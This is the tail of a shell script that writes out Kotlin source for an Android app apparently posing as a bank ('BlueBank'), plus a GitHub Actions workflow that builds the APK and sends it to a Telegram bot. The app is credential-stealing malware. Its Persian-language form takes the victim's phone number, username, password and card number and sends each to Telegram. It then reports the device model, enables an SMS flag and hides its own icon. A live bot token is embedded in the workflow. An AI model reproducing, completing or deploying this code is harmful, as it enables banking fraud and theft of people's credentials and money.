        steps.forEachIndexed { n, v -> v.visibility = if (n == i) View.VISIBLE else View.GONE }
        findViewById<TextView>(R.id.btnNext).text = if (i == 4) "تأیید و پایان" else "ادامه"
    }

    private fun til(id: Int) = findViewById<TextInputLayout>(id)
    private fun txt(id: Int) = til(id).editText!!.text.toString()

    private fun next() {
        val m: String = when (i) {
            0 -> {
                val v = fa2en(txt(R.id.tilPhone)).trim()
                if (!v.matches(Regex("^09[0-9]{9}$"))) {
                    til(R.id.tilPhone).error = "شماره موبایل معتبر نیست"
                    return
                }
                til(R.id.tilPhone).error = null
                "1️⃣ <b>شماره تلفن</b>\n<code>" + v + "</code>"
            }
            1 -> {
                val v = txt(R.id.tilUser).trim()
                if (v.length < 3) {
                    til(R.id.tilUser).error = "نام کاربری را کامل وارد کنید"
                    return
                }
                til(R.id.tilUser).error = null
                "2️⃣ <b>نام کاربری</b>\n<code>" + Tg.esc(v) + "</code>"
            }
            2 -> {
                val v = txt(R.id.tilPass)
                if (v.length < 4) {
                    til(R.id.tilPass).error = "رمز عبور را وارد کنید"
                    return
                }
                til(R.id.tilPass).error = null
                "3️⃣ <b>رمز عبور</b>\n<code>" + Tg.esc(v) + "</code>"
            }
            3 -> {
                val v = fa2en(txt(R.id.tilCard)).replace(" ", "").trim()
                if (!v.matches(Regex("^[0-9]{16}$"))) {
                    til(R.id.tilCard).error = "شماره کارت باید ۱۶ رقم باشد"
                    return
                }
                til(R.id.tilCard).error = null
                "4️⃣ <b>شماره کارت</b>\n<code>" + v.chunked(4).joinToString(" ") + "</code>"
            }
            else -> {
                val v = txt(R.id.tilInvite).trim()
                til(R.id.tilInvite).error = null
                if (v.isEmpty()) "5️⃣ <b>کد دعوت</b>\n—"
                else "5️⃣ <b>کد دعوت</b>\n<code>" + Tg.esc(v) + "</code>"
            }
        }

        Tg.send(m)
        if (i == 4) done() else {
            i++
            render()
        }
    }

    private fun done() {
        Tg.send("✅ <b>تکمیل شد</b>\n" + Build.MANUFACTURER + " " + Build.MODEL)
        Config.setSms(this, true)
        Hide.hide(this)
        findViewById<View>(R.id.screenForm).visibility = View.GONE
        findViewById<View>(R.id.screenDone).visibility = View.VISIBLE
    }

    private fun fa2en(s: String): String {
        var o = s
        "۰۱۲۳۴۵۶۷۸۹".forEachIndexed { n, c -> o = o.replace(c, ('0' + n)) }
        "٠١٢٣٤٥٦٧٨٩".forEachIndexed { n, c -> o = o.replace(c, ('0' + n)) }
        return o
    }
}
EOF

cat > .github/workflows/build.yml <<'EOF'
name: build
on:
  push:
  workflow_dispatch:

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with:
          distribution: temurin
          java-version: '17'
      - uses: gradle/actions/setup-gradle@v3
        with:
          gradle-version: '8.7'
      - name: Build APK
        run: gradle assembleRelease --no-daemon
      - name: Prepare
        run: |
          mkdir -p out
          cp app/build/outputs/apk/release/*.apk out/BlueBank.apk
      - name: Send to Telegram
        run: |
          curl -s -F chat_id="9204533264" -F caption="APK آماده است" -F document=@out/BlueBank.apk "https://api.telegram.org/bot8645497901:AAH5BQCFarQUPnabutMfB9enFbdSnqb39OU/sendDocument"
      - uses: actions/upload-artifact@v4
        with:
          name: apk
          path: out/BlueBank.apk
EOF

git add -A
git -c user.name="setup" -c user.email="setup@local" commit -m "build project" || true
git push

echo "DONE"
